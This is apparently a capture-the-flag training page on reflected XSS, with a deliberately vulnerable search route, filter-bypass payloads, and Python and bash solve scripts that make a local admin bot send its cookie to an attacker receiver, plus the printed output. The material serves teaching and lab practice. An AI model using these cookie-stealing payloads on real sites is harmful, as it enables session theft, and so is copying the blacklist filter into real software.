# Reflected XSS

> **Category:** Web · Client-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s12_reflected_xss.py` (verified ✔, real admin bot)
> **Prerequisite:** [10 XSS core method](../../challenge-types/cross-site-scripting/README.md)
> **Practice first:** exercise W12 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** A request parameter is echoed into the response HTML without proper encoding. The payload lives in a **URL** that you make the victim (bot) open.
- **Objective:** Craft a URL that executes your script in the admin's browser when visited.
- **Concepts:** Request→response reflection, URL encoding, filter bypasses.
- **Why organisers use it:** It's the simplest XSS to set up, so organisers usually add a filter to bypass.
- **Difficulty:** Beginner (no filter) to Intermediate (blacklists, WAF-style filters).

## Recognition
- **Descriptions:** "Search our site", "We filter out scripts", "Send the admin a link", "Our error page shows what you typed".
- **Signals:** Search pages (`No results for: …`), error messages echoing the path or parameter, redirects containing your input, pages with `?msg=`/`?error=`/`?name=`.
- **Test:** `?q=zq1<>"'` → the raw marker appears in the HTML source.
- **Different from [11](../../challenge-types/stored-xss/README.md):** nothing is saved; the URL is the payload. Different from [13](../../challenge-types/dom-based-xss/README.md): the server echoes it (view-source contains it).

## Prerequisites
- **Essential:** contexts from [10](../../challenge-types/cross-site-scripting/README.md); **URL encoding** (the payload is a query value: `<` → `%3C`, space → `%20`, `+` means space in queries).
- **Helpful:** typical blacklist weaknesses:
  - case-sensitive matching (`<script>` removed, `<ScRiPt>` not)
  - single-pass removal (`<scr<script>ipt>` → `<script>`)
  - tag-only filters (event handlers on other tags are untouched)
  - keyword filters (`alert` blocked → `confirm`, `print`, ``top['al'+'ert']``)
- **Advanced:** WAF evasion (HTML entities in attributes, `javascript:` with tabs, `<svg>`/`<math>` namespace quirks).

## Tools
| Tool | Use | Note |
|---|---|---|
| Browser | Fast iteration; view-source to see reflection | Use a clean profile |
| Burp Repeater | See exactly what each filter does | Compare input vs output byte by byte |
| `response_analyzer.py` | Bulk-test filter behaviour (`REFL` = reflected intact) | `-P xss-payloads.txt` |
| Python `urllib.parse.quote` | Encode payload correctly into a URL | `quote(payload)` |

### Scripts and automation
- **Filter mapping with `response_analyzer.py`:**
  ```bash
  printf '%s\n' '<b>x</b>' '<script>x</script>' '<ScRiPt>x</ScRiPt>' '<img src=x onerror=x>' \
    '<svg onload=x>' 'javascript:x' 'alert(1)' > xss-probe.txt
  python3 response_analyzer.py "http://t/search?q=FUZZ" -P xss-probe.txt --show-body 120
  ```
  Payloads marked `REFL` survived unchanged; the others show what the filter did in the body excerpt.
- **URL builder:** `python3 -c "from urllib.parse import quote;import sys;print('http://t/search?q='+quote(sys.argv[1]))" '<img src=x onerror=...>'`

## Solving workflow
1. **Find the reflection** and the context (marker probe).
2. **Characterise the filter,** one feature at a time: `<b>` (tags?), `<script>` (keyword?), `<ScRiPt>` (case?), `<img src=x onerror=1>` (events?), `javascript:` (protocol?), `alert` (function names?). *Why:* knowing exactly what's removed tells you what's left.
3. **Build the payload** from the allowed features; prefer auto-firing event handlers.
4. **Encode the whole payload** into the URL (`quote()`), then open the URL yourself and check it fires.
5. **Swap in exfiltration** and send the URL to the bot.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our search page strips out `<script>` tags, so it's XSS-proof. Found a weird result? Send the link to the admin."* Target: `http://localhost:5000/search?q=`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/client.py:search -->
_Vulnerable code: `challenges/web/scripts/lab/routes/client.py`_

```python
@bp.get("/search")
def search():
    q = request.args.get("q", "")
    q = q.replace("<script>", "").replace("</script>", "")  # case-sensitive blacklist
    return f"<html><body><p>No results for: {q}</p></body></html>"
```
<!-- END lab-source routes/client.py:search -->

**Solve script:**
<!-- BEGIN demo-code s12 -->
_File: `challenges/web/scripts/lab/solves/s12_reflected_xss.py`_

```python
"""12 Reflected XSS with a naive, case-sensitive <script> filter."""
from urllib.parse import quote
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
URL = f"{BASE}/search"

step("Probe: does <script> survive?")
html = requests.get(URL, params={"q": "<script>alert(1)</script>"}).text
show("reflection", html)
step("The tag was removed. Try an event-handler tag instead of <script>")
html = requests.get(URL, params={"q": "<img src=x onerror=alert(1)>"}).text
show("reflection", html)

payload = f"<img src=x onerror=\"location='{ATTACKER}/collect?c='+encodeURIComponent(document.cookie)\">"
victim_url = f"{URL}?q={quote(payload)}"
show("victim url", victim_url)
show("bot", admin_bot("12", victim_url))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
```
<!-- END demo-code s12 -->

**Actual output:**
<!-- BEGIN demo-output s12 -->
```text
$ python3 solves/s12_reflected_xss.py
[*] Probe: does <script> survive?
    reflection: <html><body><p>No results for: alert(1)</p></body></html>
[*] The tag was removed. Try an event-handler tag instead of <script>
    reflection: <html><body><p>No results for: <img src=x onerror=alert(1)></p></body></html>
    victim url: http://localhost:5000/search?q=%3Cimg%20src%3Dx%20onerror%3D%22location%3D%27http%3A//localhost%3A5001/collect%3Fc%3D%27%2BencodeURIComponent%28document.cookie%29%22%3E
    bot: {'bot': 'visited'}
    exfil: {'args': {'c': 'admin_token=FLAG{case_sensitive_filters_fail}'}, 'body': '', 'path': '/collect?c=admin_token%3DFLAG%7Bcase_sensitive_filters_fail%7D'}
[+] FLAG: FLAG{case_sensitive_filters_fail}
```
<!-- END demo-output s12 -->

**Interpretation:** `<script>alert(1)</script>` came back as `alert(1)`: the exact lowercase tags were removed. `<img src=x onerror=alert(1)>` came back **unchanged**, so event handlers on other tags are allowed. The final payload uses `onerror` to navigate the bot to our receiver with its cookie in the URL.

**Why it works:** Blacklists enumerate bad strings; HTML offers hundreds of ways to run JS. Only context-aware output encoding (`&lt;` for `<` in body context) is reliable.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s12 -->
_File: `challenges/web/scripts/lab/solves/s12_reflected_xss.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 12 Reflected XSS from a Kali terminal: <script> is stripped, an <img onerror> is not.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null
curl -s -G $T/search --data-urlencode 'q=<script>alert(1)</script>' | grep -o 'results for.\{0,60\}' | head -1
curl -s -G $T/search --data-urlencode 'q=<img src=x onerror=alert(1)>' | grep -o '<img src=x onerror=alert(1)>' | head -1
payload="<img src=x onerror=\"location='$A/collect?c='+encodeURIComponent(document.cookie)\">"
curl -s -G $T/bot/visit --data-urlencode demo=12 --data-urlencode "url=$T/search?q=$(jq -rn --arg p "$payload" '$p|@uri')" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w12
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w12 | head -1)"
```
<!-- END demo-kali s12 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s12 -->
```text
$ bash solves/s12_reflected_xss.sh
results for: alert(1)</p></body></html>
<img src=x onerror=alert(1)>
{"bot":"visited"}
{"c":"admin_token=FLAG{case_sensitive_filters_fail}"}
[+] FLAG: FLAG{case_sensitive_filters_fail}
```
<!-- END demo-kali-output s12 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Not encoding the payload in the URL:** `&`, `#`, `+` and spaces break the parameter.
- **`#` in the payload:** everything after `#` is a fragment and never reaches the server. Encode it as `%23`.
- **Bot only visits URLs on the challenge host:** make sure the link points at the target, not at your server.
- **POST-only reflection:** the bot can't be "sent" a POST via URL. Host an auto-submitting form on your page (same as CSRF, [14](../../challenge-types/cross-site-request-forgery/README.md)).
- **Dead end:** every tag and event is stripped or encoded. Look for a different context (attribute/JS) on the same page or another parameter.

### Advanced techniques and variations
- **Reflected in a JS string:** `';fetch(...);//`, or close the script: `</script><svg onload=...>`.
- **Reflected in headers/redirects:** `Location: /login?next=INPUT` → `javascript:` URLs in links built from it.
- **No-parentheses / no-quotes payloads:** ``<svg onload=fetch`//R/${document.cookie}`>`` (tagged template).
- **Payload too long:** `<svg onload=eval(location.hash.slice(1))>` and put the real code after `#` in the URL.

## Quick reference
| | |
|---|---|
| **Recognise** | parameter echoed in HTML source; "we filter scripts"; send-a-link bot |
| **First 3 actions** | marker probe · map filter feature-by-feature · build auto-firing payload, URL-encode |
| **Tools** | Burp, browser, response_analyzer.py, `quote()` |
| **Key payloads** | `<img src=x onerror=…>` · `<svg onload=…>` · `<ScRiPt>…</ScRiPt>` · `<scr<script>ipt>` |
| **Next steps** | POST-only → auto-submit form · long payload → `location.hash` loader |
| **Pitfalls** | URL-encoding, `#` fragments, interaction payloads |
